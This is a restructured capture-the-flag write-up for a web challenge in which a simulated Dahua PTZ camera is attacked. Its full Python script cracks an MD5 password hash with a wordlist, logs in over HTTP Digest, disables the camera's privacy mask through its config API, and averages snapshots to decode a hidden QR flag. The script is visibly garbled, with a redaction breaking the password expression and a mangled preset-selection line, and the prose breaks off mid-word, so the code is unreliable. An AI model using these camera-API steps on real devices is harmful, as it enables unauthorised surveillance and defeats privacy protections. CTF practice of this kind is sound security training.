# Operation (DroneOps PTZ Camera)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-84D79518A867FD67`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2026/bsides-vilnius/web/operation/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2026/bsides-vilnius/web/operation/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

A leaked "technician pack" exposes a Dahua PTZ surveillance camera. I cracked the camera password from an MD5 "verification value", logged in over HTTP Digest, and recovered a QR-coded marker that was hidden behind a privacy mask and obscured by night-vision grain. The mask comes off via the config API, and the random per-frame IR noise is defeated by averaging many snapshots of a fixed PTZ preset — no need to wait for the time-gated "color mode". The denoised QR decodes to the flag.

## Concept

Reproduce the documented solution for Operation (DroneOps PTZ Camera) and recover the flag.

## Objective

Reproduce the documented solution for Operation (DroneOps PTZ Camera) and recover the flag.

## Prerequisites

- Python 3 (requests with HTTP Digest auth, numpy, opencv, Pillow, pyzbar) The Dahua HTTP API (snapshot.cgi, ptz.cgi, configManager.cgi) An English wordlist for the MD5 crack

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- Step 2: Three obstacles, three fixes — on one connection
- Flag

## Tools

python

## Phases

### analysis: Step 2: Three obstacles, three fixes — on one connection

First thought: "The chat lists exactly three blockers, so this is really three small problems stacked on the same session." The 'short-term memory loss' line was the key constraint: PTZ position and auth state live per-TCP-connection, so everything has to ride one keep-alive requests.Session. The default view: random per-frame IR "night grain" buries everything — a single snapshot is unreadable.* 1. Persistent connection — a single session, so GotoPreset and snapshot share the same TCP connectio

```python
#!/usr/bin/env python3
# Full solve: technician_pack.zip -> flag
import io, hashlib, zipfile, requests
import numpy as np, cv2
from PIL import Image
from requests.auth import HTTPDigestAuth
from pyzbar.pyzbar import decode

BASE = "http://{target_ip}:8080"
VERIFICATION = "1f00e9760053c2541d7cebf843a9a73a"   # from incident_report_882_chat.md

# --- 1. Crack MD5(password): dictionary word + year OR + two digits ---
words = [w.strip() for w in open("words.txt") if w.strip()]   # any English wordlist
suffixes = [str(y) for y in range(1990, 2027)] + ["%02d" % i for i in range(100)]
password = <REDACTED_SECRET>
    cand
    for w in words for base in {w, w.capitalize(), w.upper()} for s in suffixes
    if hashlib.md5((cand := base + s).encode()).hexdigest() == VERIFICATION
)
print("[+] password:", password)            # -> solar99

# --- 2. Persistent Digest session (auth has "short-term memory loss") ---
s = requests.Session()
s.headers["Connection"] = "keep-alive"
s.auth = HTTPDigestAuth("dave", password)   # admin is disabled; guard 'dave'
assert s.get(f"{BASE}/cgi-bin/magicBox.cgi?action=getSystemInfo", timeout=15).ok

def goto(n):
    s.get(f"{BASE}/cgi-bin/ptz.cgi?action=start&channel=0"
          f"&code=GotoPreset&arg1=0&arg2={n}&arg3=0", timeout=15)

def frame():
    r = s.get(f"{BASE}/cgi-bin/snapshot.cgi", timeout=25)
    return np.asarray(Image.open(io.BytesIO(r.content)).convert("L"), float)

# --- 3. Locate masked preset (anomalous dark region) ---
s.get(f"{BASE}/cgi-bin/configManager.cgi?action=setConfig"
      f"&PrivacyMasking[0][0].Enable=true", timeout=15)
def avg(n, N=25):
    goto(n)
    return sum(frame() for _ in range(N)) / N
masked = max(range(1, 421), key=lambda n: (avg(n, 12)  283
print("[+] masked preset:", masked)

# --- 4. Disable mask, denoise by averaging, decode QR ---
goto(masked)
s.get(f"{BASE}/cgi-bin/configManager.cgi?action=setConfig"
      f"&PrivacyMasking[0][0].Enable=false", timeout=15)
clean = avg(masked, 80).astype("uint8")
img = Image.fromarray(clean)

# auto-crop the bright sign, upscale, decode
_, th = cv2.threshold(clean, 180, 255, cv2.THRESH_BINARY)
cnts, _ = cv2.findContours(th, cv2.RETR_EXTERNAL, cv2.CHAIN_APPROX_SIMPLE)
x, y, w, h = sorted((cv2.boundingRect(c) for c in cnts if cv2.boundingRect(c)[2] < 400),
                    key=lambda b: -b[2] * b[3])[0]
crop = img.crop((x - 20, y - 20, x + w + 20, y + h + 20)).resize(((w + 40) * 5, (h + 40) * 5))
print("[+] FLAG:", decode(crop)[0].data.decode())
```

**Expected:** [+] password: <REDACTED_SECRET>
[+] masked preset: 283
[+] FLAG: <REDACTED_FLAG>

### flag_recovery: Flag

← Back to BSides Vilnius 2026

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2026/bsides-vilnius/web/operation/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2026/bsides-vilnius/web/operation/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
